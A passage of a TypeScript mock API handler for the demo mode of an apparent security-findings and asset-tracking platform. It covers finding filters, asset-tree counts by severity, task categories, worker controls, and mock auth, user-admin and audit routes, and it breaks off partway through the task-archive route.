  if (taskID === "__unassigned__") list = list.filter((finding) => !finding.task_id);
  else if (taskID) list = list.filter((finding) => finding.task_id === taskID);
  return list;
}

function mockFindingMatchesQuery(finding: (typeof mockFindings)[number], query: string | null): boolean {
  const needle = query?.trim().toLowerCase();
  if (!needle) return true;
  return [finding.name, finding.vulnclass, finding.summary, finding.evidence, finding.report].some((value) =>
    String(value ?? "")
      .toLowerCase()
      .includes(needle),
  );
}

// ── "By asset" view ────────────────────────────────────────────────────────────
// The backend builds the tree in db/finding_assets.go (only assets with findings + ancestors filled in level by level; counts are
// deduplicated and accumulated along ancestor chains). Here the same parent-child priority is replayed in memory so the demo's hierarchy,
// counts, and subtree filtering match the real backend.

const UNASSIGNED_ASSET = "__none__";

function mockAssetLabel(asset: (typeof mockAssets)[number]): string {
  // Services without a URL get a port appended; otherwise the label would be identical to the host IP/domain row (consistent with the backend).
  if (asset.type === "service" && !asset.url) {
    const host = asset.domain || asset.ip;
    if (host && asset.port) return `${host}:${asset.port}`;
  }
  return asset.url || asset.domain || asset.ip || asset.app_name || `#${asset.id}`;
}

// mockAssetHost matches the backend hostPortOf: domain first, then the host from the URL, then ip.
function mockAssetHost(asset: (typeof mockAssets)[number]): { host: string; port: number } {
  let host = asset.domain ?? "";
  let port = asset.port ?? 0;
  if (!host && asset.url) {
    try {
      const url = new URL(asset.url);
      host = url.hostname.replace(/^\[|\]$/g, "");
      if (!port) port = Number(url.port) || (url.protocol === "https:" ? 443 : 80);
    } catch {
      // Fall back to ip for invalid URLs.
    }
  }
  if (!host) host = asset.ip ?? "";
  return { host, port };
}

interface MockAssetTreeNode {
  key: string;
  parent?: string;
  kind: string;
  label: string;
  asset_id?: number;
  company_id?: number;
  self: number;
  total: number;
  critical: number;
  high: number;
  medium: number;
  low: number;
  last_found_at: string;
}

// mockBuildAssetTree builds the asset tree from a set of findings (already filtered by other conditions).
function mockBuildAssetTree(list: (typeof mockFindings)[number][]): MockAssetTreeNode[] {
  const hit = new Set<number>();
  for (const finding of list) {
    for (const ref of finding.assets ?? []) hit.add(Number(ref.id));
  }

  // Collect hit assets + fill in ancestors level by level (host service / subdomain / IP / root domain).
  const picked = new Map<number, (typeof mockAssets)[number]>();
  for (const asset of mockAssets) if (hit.has(asset.id)) picked.set(asset.id, asset);
  for (let round = 0; round < 4; round++) {
    const before = picked.size;
    for (const asset of [...picked.values()]) {
      const { host } = mockAssetHost(asset);
      const wanted = mockAssets.filter((candidate) => {
        if (picked.has(candidate.id)) return false;
        if (asset.type === "endpoint" && candidate.type === "service") {
          return mockAssetHost(candidate).host === host;
        }
        if (asset.type === "service" || asset.type === "endpoint") {
          return (
            (candidate.type === "subdomain" && candidate.domain === host) ||
            (candidate.type === "ip" && candidate.ip === host)
          );
        }
        if (asset.type === "subdomain") {
          return candidate.type === "root_domain" && candidate.domain === asset.root_domain;
        }
        return false;
      });
      for (const candidate of wanted) picked.set(candidate.id, candidate);
    }
    if (picked.size === before) break;
  }

  const nodes = new Map<string, MockAssetTreeNode>();
  const parentOf = new Map<string, string>();
  const key = (id: number) => `a:${id}`;
  for (const asset of picked.values()) {
    nodes.set(key(asset.id), {
      key: key(asset.id),
      kind: asset.type,
      label: mockAssetLabel(asset),
      asset_id: asset.id,
      company_id: asset.company_id,
      self: 0,
      total: 0,
      critical: 0,
      high: 0,
      medium: 0,
      low: 0,
      last_found_at: "",
    });
  }

  // Parent-child relation: same priority order as firstOf in db/finding_assets.go.
  const find = (predicate: (a: (typeof mockAssets)[number]) => boolean) => {
    const asset = [...picked.values()].find(predicate);
    return asset ? key(asset.id) : "";
  };
  for (const asset of picked.values()) {
    const { host, port } = mockAssetHost(asset);
    let parent = "";
    if (asset.type === "subdomain") {
      parent = find((a) => a.type === "root_domain" && a.domain === asset.root_domain);
    } else if (asset.type === "service") {
      parent =
        find((a) => a.type === "subdomain" && (a.domain === asset.domain || a.domain === host)) ||
        find((a) => a.type === "ip" && (a.ip === asset.ip || a.ip === host)) ||
        find((a) => a.type === "root_domain" && a.domain === asset.root_domain);
    } else if (asset.type === "endpoint") {
      parent =
        find((a) => {
          if (a.type !== "service") return false;
          const svc = mockAssetHost(a);
          return svc.host === host && svc.port === port;
        }) ||
        find((a) => a.type === "service" && mockAssetHost(a).host === host) ||
        find((a) => a.type === "subdomain" && (a.domain === host || a.domain === asset.domain)) ||
        find((a) => a.type === "ip" && (a.ip === host || a.ip === asset.ip)) ||
        find((a) => a.type === "root_domain" && a.domain === asset.root_domain);
    }
    if (parent && parent !== key(asset.id)) {
      parentOf.set(key(asset.id), parent);
      const node = nodes.get(key(asset.id));
      if (node) node.parent = parent;
    }
  }

  // Company level: only fill in for top-level assets that actually have an owner (root domain / IP / app); ownerless ones are top-level themselves.
  for (const node of [...nodes.values()]) {
    if (node.parent || !node.company_id) continue;
    if (!["root_domain", "ip", "app"].includes(node.kind)) continue;
    const company = mockCompanies.find((candidate) => candidate.id === node.company_id);
    if (!company) continue;
    const companyKey = `c:${company.id}`;
    if (!nodes.has(companyKey)) {
      nodes.set(companyKey, {
        key: companyKey,
        kind: "company",
        label: company.name,
        company_id: company.id,
        self: 0,
        total: 0,
        critical: 0,
        high: 0,
        medium: 0,
        low: 0,
        last_found_at: "",
      });
    }
    node.parent = companyKey;
    parentOf.set(node.key, companyKey);
  }

  // Counts: a finding walks up each asset's ancestor chain, collects a deduplicated key set, then +1 each.
  const unassigned: MockAssetTreeNode = {
    key: UNASSIGNED_ASSET,
    kind: "none",
    label: "Unlinked assets",
    self: 0,
    total: 0,
    critical: 0,
    high: 0,
    medium: 0,
    low: 0,
    last_found_at: "",
  };
  const bump = (node: MockAssetTreeNode, finding: (typeof mockFindings)[number]) => {
    node.total++;
    if (finding.severity === "critical") node.critical++;
    else if (finding.severity === "high") node.high++;
    else if (finding.severity === "medium") node.medium++;
    else if (finding.severity === "low") node.low++;
    if (finding.ts > node.last_found_at) node.last_found_at = finding.ts;
  };
  for (const finding of list) {
    const direct = (finding.assets ?? []).map((ref) => nodes.get(`a:${ref.id}`)).filter((n) => n !== undefined);
    if (direct.length === 0) {
      bump(unassigned, finding);
      unassigned.self++;
      continue;
    }
    const touched = new Set<string>();
    for (const node of direct) {
      node.self++;
      for (let cur: string | undefined = node.key; cur; cur = parentOf.get(cur)) touched.add(cur);
    }
    for (const k of touched) {
      const node = nodes.get(k);
      if (node) bump(node, finding);
    }
  }

  const out = [...nodes.values()].filter((node) => node.total > 0);
  if (unassigned.total > 0) out.push(unassigned);
  out.sort((left, right) => {
    if ((left.kind === "none") !== (right.kind === "none")) return left.kind === "none" ? 1 : -1;
    return right.total - left.total || left.label.localeCompare(right.label);
  });
  return out;
}

// mockAssetScopeIds expands an asset tree node key into the asset id set of the whole subtree,
// synonymous with the backend applyAssetScope. miss=true means the node does not exist under the current filters → the result is always empty.
function mockAssetScopeIds(
  scope: string,
  list: (typeof mockFindings)[number][],
): { ids: Set<string>; none: boolean; miss: boolean } {
  if (scope === UNASSIGNED_ASSET) return { ids: new Set(), none: true, miss: false };
  const nodes = mockBuildAssetTree(list);
  if (!nodes.some((node) => node.key === scope)) return { ids: new Set(), none: false, miss: true };
  const children = new Map<string, MockAssetTreeNode[]>();
  for (const node of nodes) {
    if (!node.parent) continue;
    children.set(node.parent, [...(children.get(node.parent) ?? []), node]);
  }
  const ids = new Set<string>();
  const queue = [scope];
  const seen = new Set(queue);
  while (queue.length > 0) {
    const cur = queue.shift() as string;
    const node = nodes.find((candidate) => candidate.key === cur);
    if (node?.asset_id) ids.add(String(node.asset_id));
    for (const child of children.get(cur) ?? []) {
      if (seen.has(child.key)) continue;
      seen.add(child.key);
      queue.push(child.key);
    }
  }
  return { ids, none: false, miss: ids.size === 0 };
}

// mockApplyAssetScope narrows a set of findings by asset_scope. "Unlinked" covers both findings with empty assets
// and findings pointing to deleted assets, matching the bucket on the tree.
function mockApplyAssetScope(
  list: (typeof mockFindings)[number][],
  scope: string | null,
): (typeof mockFindings)[number][] {
  if (!scope) return list;
  const { ids, none, miss } = mockAssetScopeIds(scope, list);
  if (none) {
    return list.filter((finding) => {
      const refs = finding.assets ?? [];
      return refs.length === 0 || refs.every((ref) => !mockAssets.some((a) => String(a.id) === ref.id));
    });
  }
  if (miss) return [];
  return list.filter((finding) => (finding.assets ?? []).some((ref) => ids.has(ref.id)));
}

function mockTaskCategorySnapshot(): TaskCategory[] {
  return mockTaskCategories.map((category) => ({
    ...category,
    task_count: mockTasks.filter((task) => task.category_id === category.id).length,
  }));
}

function normalizedMockTaskCategoryName(value: unknown): string {
  const name = normalizedTemplateName(value);
  if (!name) throw new Error("category name cannot be empty");
  if (name.length > 80) throw new Error("category name must be at most 80 characters");
  const lower = name.toLowerCase();
  if (lower === "未分类" || lower === "uncategorized") throw new Error("category name is reserved");
  return name;
}

function mockParseCategoryIDField(input: Record<string, unknown>): number | null {
  if (!Object.hasOwn(input, "category_id")) throw new Error("category_id is required");
  const raw = input.category_id;
  if (raw === null) return null;
  if (typeof raw !== "number" || !Number.isInteger(raw) || raw <= 0) throw new Error("invalid task category id");
  return raw;
}

function mockSetTaskCategoryFields(task: Task, category: TaskCategory | undefined) {
  const now = new Date().toISOString();
  if (category) {
    task.category_id = category.id;
    task.category_name = category.name;
    task.category_source = "manual";
  } else {
    task.category_id = undefined;
    task.category_name = undefined;
    task.category_source = "uncategorized";
  }
  task.category_confidence = undefined;
  task.category_reason = "";
  task.category_classifier_version = "";
  task.category_classified_at = now;
}

interface MockTaskCategoryAssignment {
  category?: TaskCategory;
  source: TaskCategorySource;
  confidence?: number;
  reason: string;
  classifierVersion: string;
  classifiedAt: string;
}

function mockResolveTaskCategoryAssignment(
  modeInput: unknown,
  categoryIDInput: unknown,
  name: string,
  description: string,
  goal: string,
): MockTaskCategoryAssignment {
  const rawMode = typeof modeInput === "string" ? modeInput.trim().toLowerCase() : "";
  const mode = rawMode || (typeof categoryIDInput === "number" ? "manual" : "auto");
  const now = new Date().toISOString();
  if (mode === "manual") {
    if (typeof categoryIDInput !== "number" || !Number.isInteger(categoryIDInput) || categoryIDInput <= 0) {
      throw new Error("category_id is required in manual category mode");
    }
    const category = mockTaskCategories.find((item) => item.id === categoryIDInput);
    if (!category) throw new Error("task category not found");
    return { category, source: "manual", reason: "", classifierVersion: "", classifiedAt: now };
  }
  if (mode === "auto") {
    if (categoryIDInput !== null && categoryIDInput !== undefined) {
      throw new Error("category_id must be omitted in auto category mode");
    }
    const classification = classifyMockTaskCategory(name, description, goal);
    if (!classification) {
      return {
        source: "uncategorized",
        reason: "未命中可靠分类规则",
        classifierVersion: MOCK_TASK_CATEGORY_CLASSIFIER_VERSION,
        classifiedAt: now,
      };
    }
    const category = mockTaskCategories.find((item) => item.system_key === classification.key);
    if (!category) {
      return {
        source: "uncategorized",
        reason: "系统任务分类不可用",
        classifierVersion: MOCK_TASK_CATEGORY_CLASSIFIER_VERSION,
        classifiedAt: now,
      };
    }
    return {
      category,
      source: "auto",
      confidence: classification.confidence,
      reason: classification.reason,
      classifierVersion: MOCK_TASK_CATEGORY_CLASSIFIER_VERSION,
      classifiedAt: now,
    };
  }
  if (mode === "none") {
    if (categoryIDInput !== null && categoryIDInput !== undefined) {
      throw new Error("category_id must be omitted in none category mode");
    }
    return { source: "uncategorized", reason: "", classifierVersion: "", classifiedAt: now };
  }
  throw new Error("category_mode must be auto, manual, or none");
}

function mockScopeRows(
  companyID: number,
  input: unknown,
  existing: ScopeRow[] = [],
): { rows: ScopeRow[]; invalid: number; skipped: number } {
  if (!Array.isArray(input)) return { rows: [], invalid: 0, skipped: 0 };
  let nextID =
    mockCompanies.flatMap((company) => company.scope ?? []).reduce((max, row) => Math.max(max, row.id), 0) + 1;
  const rows: ScopeRow[] = [];
  let invalid = 0;
  let skipped = 0;
  const keys = new Set(
    existing.map((row) => `${row.kind}|${row.domain ?? row.net ?? row.value ?? row.raw.trim().toLowerCase()}`),
  );
  for (const [index, candidate] of input.entries()) {
    let rule: CompanyScopeRule | undefined;
    if (typeof candidate === "string") {
      rule = classifyCompanyScopeLine(candidate, index + 1).rule;
    } else if (candidate && typeof candidate === "object") {
      const item = candidate as { kind?: unknown; value?: unknown };
      const value = String(item.value ?? "").trim();
      if (item.kind === undefined || item.kind === "") rule = classifyCompanyScopeLine(value, index + 1).rule;
      else if (isCompanyScopeKind(item.kind)) rule = { kind: item.kind, value };
    }
    if (!rule || companyScopeRuleError(rule)) {
      invalid++;
      continue;
    }
    const normalized = normalizeCompanyScopeValue(rule);
    const row: ScopeRow = { id: nextID++, company_id: companyID, kind: rule.kind, raw: rule.value.trim() };
    if (rule.kind === "domain") row.domain = normalized;
    else if (rule.kind === "ip") row.net = `${normalized}/${normalized.includes(":") ? 128 : 32}`;
    else if (rule.kind === "cidr") row.net = normalized;
    else row.value = normalized;
    const key = `${row.kind}|${row.domain ?? row.net ?? row.value}`;
    if (keys.has(key)) {
      skipped++;
      continue;
    }
    keys.add(key);
    rows.push(row);
  }
  return { rows, invalid, skipped };
}

function mockProfileResolution(profileID: number | undefined, source: TaskLLMResolution["source"]): TaskLLMResolution {
  const profile = D.llmProfiles.find((item) => Number(item.id) === profileID);
  if (!profile) {
    return { name: "", format: "", model: "", source, available: false, reason: "LLM configuration not found" };
  }
  return {
    profile_id: Number(profile.id),
    name: profile.name,
    format: profile.format,
    model: profile.model,
    source,
    available: Boolean(profile.api_key_hint),
    reason: profile.api_key_hint ? undefined : "LLM configuration has no API key set",
  };
}

// Mirrors the backend precedence in server/task_resolution.go:
// Agent binding → task LLM configuration chain → global configuration → environment configuration.
function mockRoleResolution(task: Task, agentKey: "mainagent" | "planner" | "worker"): TaskLLMResolution {
  const agent = D.agents.find((item) => item.key === agentKey);
  if (agent?.llm_profile_id) {
    const bound = mockProfileResolution(agent.llm_profile_id, "agent_binding");
    if (bound.available) return bound;
  }
  if (task.llm_profile_ids?.length) {
    if (task.active_llm_profile_id === undefined) {
      return {
        name: "",
        format: "",
        model: "",
        source: "task_chain",
        available: false,
        reason: "task LLM configuration chain quota exhausted",
      };
    }
    return mockProfileResolution(task.active_llm_profile_id, "task_chain");
  }
  const globalProfile = D.llmProfiles.find((item) => item.is_default);
  if (globalProfile) return mockProfileResolution(Number(globalProfile.id), "global_profile");
  return {
    name: "Global configuration",
    format: D.llmConfig.provider,
    model: D.llmConfig.model,
    source: "environment",
    available: true,
  };
}

function bodyIDs(value: unknown): string[] {
  if (!Array.isArray(value)) return [];
  const ids = [...new Set(value.map((item) => String(item)).filter(Boolean))];
  if (ids.length > 100) throw new Error("batch operations support at most 100 IDs");
  return ids;
}

type MockIntentControlResult = { ok: boolean; state?: string; error?: string };
type MockWorkerMessage = {
  intentId: string;
  message: string;
  state: "open" | "running";
  activitySeq: number;
};

const mockWorkerMessages = new Map<string, MockWorkerMessage>();
let nextMockWorkerMessageActivitySeq = mockActivity.reduce((maximum, item) => Math.max(maximum, item.seq), 0) + 1;

function controlMockIntent(id: string, action: "pause" | "resume"): MockIntentControlResult {
  const intent = mockIntents.find((item) => item.id === id);
  if (!intent) return { ok: false, error: "intent not found" };
  const requiredState = action === "pause" ? "running" : "paused";
  if (intent.inherited || intent.state !== requiredState) {
    return { ok: false, state: intent.state, error: "Worker state has changed" };
  }
  intent.state = action === "pause" ? "paused" : "open";
  return { ok: true, state: intent.state };
}

function sendMockWorkerMessage(
  id: string,
  message: string,
  requestId: string,
): MockIntentControlResult & { activitySeq?: number; requestId?: string } {
  const normalizedMessage = message.trim();
  const normalizedRequestId = requestId.trim();
  if (!normalizedRequestId) return { ok: false, error: "request_id cannot be empty" };
  const previous = mockWorkerMessages.get(normalizedRequestId);
  if (previous) {
    if (previous.intentId !== id || previous.message !== normalizedMessage) {
      return { ok: false, error: "request_id already used by another Worker message" };
    }
    return {
      ok: true,
      state: previous.state,
      activitySeq: previous.activitySeq,
      requestId: normalizedRequestId,
    };
  }
  const intent = mockIntents.find((item) => item.id === id);
  if (!intent) return { ok: false, error: "intent not found" };
  if (intent.inherited || intent.state !== "paused") {
    return { ok: false, state: intent.state, error: "only a paused Worker can receive messages; pause it first" };
  }
  if (!normalizedMessage) return { ok: false, state: intent.state, error: "message cannot be empty" };
  if (Array.from(normalizedMessage).length > 4000) {
    return { ok: false, state: intent.state, error: "message cannot exceed 4000 characters" };
  }

  // The real endpoint transitions the intent paused->running, records the user turn,
  // and runs it in a dedicated goroutine outside the worker pool. Keep the mock in
  // sync: flip to running immediately and emit the visible user activity.
  intent.state = "running";
  const activitySeq = nextMockWorkerMessageActivitySeq++;
  const workerMessage: MockWorkerMessage = {
    intentId: id,
    message: normalizedMessage,
    state: "running",
    activitySeq,
  };
  mockWorkerMessages.set(normalizedRequestId, workerMessage);
  mockActivity.push({
    seq: activitySeq,
    intent_id: id,
    worker: "user",
    ts: new Date().toISOString(),
    kind: "user",
    summary: normalizedMessage,
    detail: normalizedMessage,
  } satisfies Activity);
  return {
    ok: true,
    state: workerMessage.state,
    activitySeq: workerMessage.activitySeq,
    requestId: normalizedRequestId,
  };
}

function controlMockTask(id: string, action: "pause" | "resume"): BatchControlItem {
  const task = mockTasks.find((item) => item.id === id);
  if (!task) return { id, ok: false, error: "task not found" };
  if (task.status === "done" || task.status === "failed" || task.status === "timeout") {
    return { id, ok: false, status: task.status, error: "a task in a final state cannot be controlled" };
  }
  if (action === "pause") {
    if (task.paused || task.status === "paused") {
      return { id, ok: false, status: task.status, error: "task is already paused" };
    }
    task.paused = true;
    task.queued = false;
    task.status = "paused";
    task.engine_mode = "paused";
  } else {
    if (!task.paused && task.status !== "paused") {
      return { id, ok: false, status: task.status, error: "task is not paused" };
    }
    task.paused = false;
    task.queued = false;
    task.status = "running";
    task.engine_mode = "exploring";
  }
  return { id, ok: true, status: task.status, queued: false };
}

function sortMockConversations() {
  mockConversations.sort((a, b) => {
    const aPinned = a.pinned_at ? 1 : 0;
    const bPinned = b.pinned_at ? 1 : 0;
    if (aPinned !== bPinned) return bPinned - aPinned;
    const aTime = a.pinned_at ?? a.updated_at;
    const bTime = b.pinned_at ?? b.updated_at;
    return bTime.localeCompare(aTime) || b.id - a.id;
  });
}

function sortMockTasks() {
  mockTasks.sort((a, b) => {
    const aPinned = a.pinned_at ? 1 : 0;
    const bPinned = b.pinned_at ? 1 : 0;
    if (aPinned !== bPinned) return bPinned - aPinned;
    if (a.pinned_at !== b.pinned_at) return (b.pinned_at ?? "").localeCompare(a.pinned_at ?? "");
    return b.id.localeCompare(a.id, undefined, { numeric: true });
  });
}

function normalizedTemplateName(value: unknown): string {
  return String(value ?? "")
    .trim()
    .split(/\s+/)
    .join(" ");
}

function parseBody(body?: BodyInit | null): Record<string, unknown> {
  if (typeof body !== "string") return {};
  try {
    return JSON.parse(body) as Record<string, unknown>;
  } catch {
    return {};
  }
}

const mockNodeCommands = new Map<number, ScanNodeCommand[]>();

export async function mockHandle<T>(method: string, rawPath: string, body?: BodyInit | null): Promise<T> {
  advanceMockRetests();
  await delay();
  const [path, qs] = rawPath.split("?");
  const q = new URLSearchParams(qs ?? "");
  const seg = path.split("/").filter(Boolean); // ["exploration","activity"]
  const m = method.toUpperCase();
  const b = parseBody(body);
  return route(m, path, seg, q, b) as T;
}

function route(m: string, path: string, seg: string[], q: URLSearchParams, b: Record<string, unknown>): unknown {
  const task = q.get("task") ?? undefined;

  if (path === "/chat/mentions" && m === "GET") {
    const kind = q.get("kind") ?? "";
    const query = (q.get("q") ?? "").trim().toLowerCase();
    const candidates = [
      ...D.findings.map((finding, index) => ({
        kind: "finding",
        id: index + 1,
        label: finding.name || finding.vulnclass,
        description: `${finding.severity} · ${finding.summary}`,
      })),
      ...D.companies.map((company) => ({
        kind: "company",
        id: company.id,
        label: company.name,
        description: "company",
      })),
      ...D.assets.map((asset) => ({
        kind: asset.type,
        id: asset.id,
        label:
          asset.type === "endpoint"
            ? `${asset.method || "GET"} ${asset.url}`
            : asset.app_name || asset.url || asset.domain || asset.ip || asset.bundle_id || `Asset #${asset.id}`,
        description: [asset.type, asset.page_title, asset.service_name, asset.bundle_id, asset.ip]
          .filter(Boolean)
          .join(" · "),
      })),
    ];
    const filtered = candidates
      .filter(
        (item) =>
          (!kind || kind === item.kind || (kind === "asset" && item.kind !== "finding" && item.kind !== "company")) &&
          (!query || String(item.id) === query || `${item.label} ${item.description}`.toLowerCase().includes(query)),
      )
      .sort(
        (a, b) =>
          Number(String(b.id) === query) - Number(String(a.id) === query) ||
          b.id - a.id ||
          a.kind.localeCompare(b.kind),
      );
    const offset = Math.max(0, Number(q.get("cursor")) || 0);
    return {
      items: filtered.slice(offset, offset + 20),
      next_cursor: offset + 20 < filtered.length ? String(offset + 20) : undefined,
    };
  }

  // ── auth: let the demo go straight to the main UI ──
  if (path === "/auth/status") return { initialized: true };
  if (path === "/auth/init") return { token: "mock-demo" };
  if (path === "/auth/login" && m === "POST") {
    const ttl = b.remember === true ? 7 * 24 * 3600 : 24 * 3600;
    return {
      token: "mock-demo",
      expires_at: new Date(Date.now() + ttl * 1000).toISOString(),
      user: mockUsers[0],
      must_change_password: mockUsers[0].must_change_password,
    };
  }
  if (path === "/auth/change-password" && m === "POST") {
    mockUsers[0] = { ...mockUsers[0], must_change_password: false, password_changed_at: new Date().toISOString() };
    return { ok: true };
  }
  if (path === "/auth/me" && m === "GET") {
    return {
      user: mockUsers[0],
      permissions: ADMIN_PERMISSIONS,
      session: mockSessions.find((session) => session.current) ?? mockSessions[0],
      must_change_password: mockUsers[0].must_change_password,
    };
  }
  if (path === "/auth/me" && m === "PATCH") {
    mockUsers[0] = {
      ...mockUsers[0],
      display_name: typeof b.display_name === "string" ? b.display_name : mockUsers[0].display_name,
      email: typeof b.email === "string" ? b.email : mockUsers[0].email,
      updated_at: new Date().toISOString(),
    };
    return { user: mockUsers[0], permissions: ADMIN_PERMISSIONS };
  }
  if (path === "/auth/logout" && m === "POST") return {};
  if (path === "/auth/sessions" && m === "GET") return { sessions: mockSessions };
  if (path === "/auth/sessions/revoke-others" && m === "POST") {
    mockSessions = mockSessions.filter((session) => session.current);
    return { revoked: 1 };
  }
  if (path === "/auth/sessions/revoke-all" && m === "POST") {
    mockSessions = [];
    return { revoked: 1 };
  }
  if (seg[0] === "auth" && seg[1] === "sessions" && seg.length === 3 && m === "DELETE") {
    mockSessions = mockSessions.filter((session) => session.id !== seg[2]);
    return {};
  }

  // ── user administration ──
  if (path === "/admin/auth-audit" && m === "GET") {
    const query = (q.get("query") ?? "").trim().toLowerCase();
    const ip = (q.get("ip") ?? "").trim().toLowerCase();
    const result = (q.get("result") ?? "").trim();
    const since = q.get("since") ? Date.parse(q.get("since") ?? "") : 0;
    const before = q.get("before") ? Date.parse(q.get("before") ?? "") : 0;
    const cursor = Number(q.get("cursor")) || 0;
    const limit = Math.min(100, Math.max(1, Number(q.get("limit")) || 50));
    const scoped = mockAudit.filter((event) => {
      if (!event.action.startsWith("auth.")) return false;
      if (since && Date.parse(event.occurred_at) < since) return false;
      if (ip && !(event.remote_addr ?? "").toLowerCase().includes(ip)) return false;
      if (!query) return true;
      return [event.actor_id, event.target].some((value) => value.toLowerCase().includes(query));
    });
    const summary = {
      sign_ins: scoped.filter((event) => event.action === "auth.login").length,
      failures: scoped.filter((event) => event.action === "auth.login_failed").length,
      unique_ips: new Set(
        scoped
          .filter((event) => event.action === "auth.login" || event.action === "auth.login_failed")
          .map((event) => event.remote_addr ?? "")
          .filter(Boolean),
      ).size,
    };
    let action = "";
    if (result === "success") action = "auth.login";
    else if (result === "failure") action = "auth.login_failed";
    else if (result === "logout") action = "auth.logout";
    else if (result === "password") action = "auth.password_change";
    const matching = scoped.filter((event) => {
      if (action && event.action !== action) return false;
      if (cursor) {
        if (before) return Date.parse(event.occurred_at) <= before && event.id < cursor;
        return event.id < cursor;
      }
      return !before || Date.parse(event.occurred_at) < before;
    });
    const events = matching.slice(0, limit);
    return {
      events,
      summary,
      next_cursor: matching.length > limit ? events[events.length - 1].id : 0,
    };
  }
  if (path === "/admin/audit" && m === "GET") {
    const scope = (q.get("scope") ?? "").trim();
    const query = (q.get("query") ?? "").trim().toLowerCase();
    const action = (q.get("action") ?? "").trim().toLowerCase();
    const actor = (q.get("actor") ?? "").trim().toLowerCase();
    const target = (q.get("target") ?? "").trim().toLowerCase();
    const limit = Math.min(200, Math.max(1, Number(q.get("limit")) || 100));
    const before = q.get("before") ? Date.parse(q.get("before") ?? "") : 0;
    const cursor = Number(q.get("cursor")) || 0;
    const matching = mockAudit.filter((event) => {
      if (
        (scope !== "user" || event.action.startsWith("user.")) &&
        (scope !== "auth" || event.action.startsWith("auth.")) &&
        (!action || event.action.toLowerCase().includes(action)) &&
        (!actor || event.actor_id.toLowerCase().includes(actor)) &&
        (!target || event.target.toLowerCase().includes(target)) &&
        (!query || event.actor_id.toLowerCase().includes(query) || event.target.toLowerCase().includes(query))
      ) {
        return false;
      }
      if (cursor) {
        if (before) return Date.parse(event.occurred_at) <= before && event.id < cursor;
        return event.id < cursor;
      }
      return !before || Date.parse(event.occurred_at) < before;
    });
    const events = matching.slice(0, limit);
    return {
      events,
      next_cursor: matching.length > limit ? events[events.length - 1].id : 0,
    };
  }
  if (path === "/admin/users" && m === "GET") {
    const query = (q.get("query") ?? "").trim().toLowerCase();
    const roleFilter = (q.get("role") ?? "").trim();
    const statusFilter = (q.get("status") ?? "").trim();
    const limit = Math.min(100, Math.max(1, Number(q.get("limit")) || 50));
    const users = mockUsers
      .filter((user) => {
        if (roleFilter && user.role !== roleFilter) return false;
        if (statusFilter === "active" && user.disabled_at) return false;
        if (statusFilter === "disabled" && !user.disabled_at) return false;
        if (!query) return true;
        return [user.username, user.display_name, user.email ?? ""].some((value) =>
          value.toLowerCase().includes(query),
        );
      })
      .slice(0, limit)
      .map(mockUserSummary);
    return { users, next_cursor: 0 };
  }
  if (path === "/admin/users" && m === "POST") {
    const username = String(b.username ?? "").trim();
    if (!username) throw new Error("Username is required");
    const now = new Date().toISOString();
    const user: User = {
      id: nextUserId(),
      username,
      display_name: String(b.display_name ?? username),
      email: typeof b.email === "string" ? b.email : "",
      source: "local",
      is_break_glass: false,
      role: b.role === "admin" || b.role === "viewer" ? b.role : "operator",
      must_change_password: true,
      created_at: now,
      updated_at: now,
    };
    mockUsers.push(user);
    const password = mockTemporaryPassword();
    mockAudit = [
      {
        id: mockAudit.reduce((max, event) => Math.max(max, event.id), 0) + 1,
        occurred_at: now,
        actor_user_id: 1,
        actor_id: mockUsers[0].username,
        action: "user.create",
        target: username,
      },
      ...mockAudit,
    ];
    return { user, temporary_password: password, must_change_password: true };
  }
  if (seg[0] === "admin" && seg[1] === "users" && seg.length === 3) {
    const id = Number(seg[2]);
    const index = mockUsers.findIndex((user) => user.id === id);
    const user = mockUsers[index];
    if (!user) throw new Error("user not found");
    if (m === "GET") return { user, active_sessions: mockUserSummary(user).active_sessions };
    if (m === "PATCH") {
      mockUsers[index] = {
        ...user,
        display_name: typeof b.display_name === "string" ? b.display_name : user.display_name,
        email: typeof b.email === "string" ? b.email : b.email === null ? null : user.email,
        role: b.role === "admin" || b.role === "operator" || b.role === "viewer" ? b.role : user.role,
        updated_at: new Date().toISOString(),
      };
      return { user: mockUsers[index] };
    }
  }
  if (seg[0] === "admin" && seg[1] === "users" && seg[3] === "disable" && m === "POST") {
    const id = Number(seg[2]);
    const index = mockUsers.findIndex((user) => user.id === id);
    if (index < 0) throw new Error("user not found");
    mockUsers[index] = { ...mockUsers[index], disabled_at: new Date().toISOString() };
    return {};
  }
  if (seg[0] === "admin" && seg[1] === "users" && seg[3] === "enable" && m === "POST") {
    const id = Number(seg[2]);
    const index = mockUsers.findIndex((user) => user.id === id);
    if (index < 0) throw new Error("user not found");
    mockUsers[index] = { ...mockUsers[index], disabled_at: null };
    return {};
  }
  if (seg[0] === "admin" && seg[1] === "users" && seg[3] === "reset-password" && m === "POST") {
    const id = Number(seg[2]);
    const index = mockUsers.findIndex((user) => user.id === id);
    if (index < 0) throw new Error("user not found");
    mockUsers[index] = { ...mockUsers[index], must_change_password: true };
    return { temporary_password: mockTemporaryPassword(), must_change_password: true };
  }
  if (seg[0] === "admin" && seg[1] === "users" && seg[3] === "sessions" && seg.length === 5 && m === "DELETE") {
    const id = Number(seg[2]);
    mockSessions = mockSessions.filter((session) => !(session.user_id === id && session.id === seg[4]));
    return {};
  }
  if (seg[0] === "admin" && seg[1] === "users" && seg[3] === "sessions" && seg[4] === "revoke-all" && m === "POST") {
    const id = Number(seg[2]);
    const before = mockSessions.length;
    mockSessions = mockSessions.filter((session) => session.user_id !== id);
    return { revoked: before - mockSessions.length };
  }
  if (seg[0] === "admin" && seg[1] === "users" && seg[3] === "sessions" && seg.length === 4 && m === "GET") {
    const id = Number(seg[2]);
    return { sessions: mockSessions.filter((session) => session.user_id === id) };
  }
  if (path === "/target-gate/posture" && m === "GET") return getMockTargetGatePosture(mockTasks);

  // ── task cold archives ──
  if (path === "/task-archives" && m === "GET") {
    const page = Math.max(1, Number(q.get("page")) || 1);
    const size = Math.min(100, Math.max(1, Number(q.get("size")) || 20));
    const query = (q.get("q") ?? "").trim().toLowerCase();
    const state = (q.get("state") ?? "").trim();
    const filtered = mockTaskArchives.filter((archive) => {
      if (state && archive.state !== state) return false;
      if (!query) return true;
      return [archive.task_id, archive.task_name, archive.task_description].some((value) =>
        String(value ?? "")
          .toLowerCase()
          .includes(query),
      );
    });
    const offset = (page - 1) * size;
    return {
      items: filtered.slice(offset, offset + size).map(publicMockTaskArchive),
      total: filtered.length,
      page,
      size,
    };
  }
  if (seg[0] === "task-archives" && seg.length === 2 && m === "GET") {
    const archive = mockTaskArchives.find((item) => item.id === Number(seg[1]));
